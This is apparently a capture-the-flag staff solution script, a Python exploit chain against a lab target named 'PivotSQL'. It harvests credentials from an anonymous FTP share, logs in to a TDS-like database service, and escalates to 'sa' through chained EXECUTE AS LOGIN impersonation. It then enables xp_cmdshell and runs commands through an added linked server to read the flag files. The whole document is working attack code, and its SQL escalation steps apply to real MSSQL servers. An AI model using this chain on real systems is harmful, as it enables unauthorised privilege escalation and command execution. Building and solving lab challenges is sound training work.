#!/usr/bin/env python3
"""
PivotSQL — full exploit chain PoC.

Usage:
    python3 exploit.py <host> --token <4-digit gauge code>

STAFF-ONLY — do not distribute to players.
"""

import argparse, socket, struct, json, ftplib, io

parser = argparse.ArgumentParser()
parser.add_argument("host",    help="target")
parser.add_argument("--token", required=True, help="4-digit gauge code")
parser.add_argument("--ftp",   type=int, default=21)
parser.add_argument("--tds",   type=int, default=1433)
parser.add_argument("--http",  type=int, default=8226)
args = parser.parse_args()

CODE = int(args.token)

# ── step 1: FTP anon → db_notes.txt ──────────────────────────────────────────
print("[*] FTP anonymous login → db_notes.txt ...")
ftp = ftplib.FTP()
ftp.connect(args.host, args.ftp, timeout=10)
ftp.login("anonymous", "anon@")
lines = []
buf   = io.BytesIO()
ftp.retrbinary("RETR corp/db_notes.txt", buf.write)
notes = buf.getvalue().decode()
print(f"   db_notes.txt:\n{notes}")
ftp.quit()

# extract creds from notes
import re
m = re.search(r"Username\s*:\s*(\S+)", notes)
u = m.group(1) if m else "svc_report"
m = re.search(r"Password\s*:\s*(\S+)", notes)
p = m.group(1) if m else "R3p0rt@cc3ss"
print(f"   Creds: {u} / {p}")

# ── TDS-lite helpers ──────────────────────────────────────────────────────────

def pkt(ptype, data):
    b = data if isinstance(data, bytes) else data.encode()
    return struct.pack(">H", len(b)) + bytes([ptype]) + b

def recv_pkt(s):
    hdr = b""
    while len(hdr) < 3: hdr += s.recv(3 - len(hdr))
    length, ptype = struct.unpack(">H", hdr[:2])[0], hdr[2]
    data = b""
    while len(data) < length: data += s.recv(length - len(data))
    return ptype, json.loads(data)

# ── step 2: TDS connect + impersonation ──────────────────────────────────────
print("[*] TDS PRELOGIN + LOGIN7 + EXECUTE AS chain ...")
s = socket.socket(); s.connect((args.host, args.tds)); s.settimeout(10)

# PRELOGIN with gauge code
s.sendall(pkt(0x12, json.dumps({"session_code": CODE})))
_, pre = recv_pkt(s)
print(f"   Server: {pre.get('server')}")

# LOGIN7
s.sendall(pkt(0x10, json.dumps({"username": u, "password": p})))
_, login_resp = recv_pkt(s)
assert "error" not in login_resp, f"Login failed: {login_resp}"
print("   Authenticated as", u)

def sql(stmt):
    s.sendall(pkt(0x01, stmt))
    _, r = recv_pkt(s)
    return r

print("  ", sql("SELECT SYSTEM_USER"))
print("  ", sql("EXECUTE AS LOGIN='sa_rpt'"))
print("  ", sql("EXECUTE AS LOGIN='sa'"))
print("  ", sql("SELECT SYSTEM_USER"))

# ── step 3: xp_cmdshell → user flag ─────────────────────────────────────────
sql("EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE")
r = sql(r"EXEC xp_cmdshell 'type C:\Users\operator\user.txt'")
user_flag = r.get("rows", [[""]])[0][0]
print(f"[+] user.txt: {user_flag}")

# ── step 4: linked server → root flag ────────────────────────────────────────
print("[*] Adding linked server SQL02 ...")
sql(f"EXEC sp_addlinkedserver 'SQL02','','SQLOLEDB','{args.host}:1434'")
r = sql(r"EXEC [SQL02].master.dbo.sp_executesql N'EXEC xp_cmdshell ''type C:\root.txt'''")
root_flag = r.get("rows", [[""]])[0][0]
print(f"[+] root.txt: {root_flag}")

s.close()
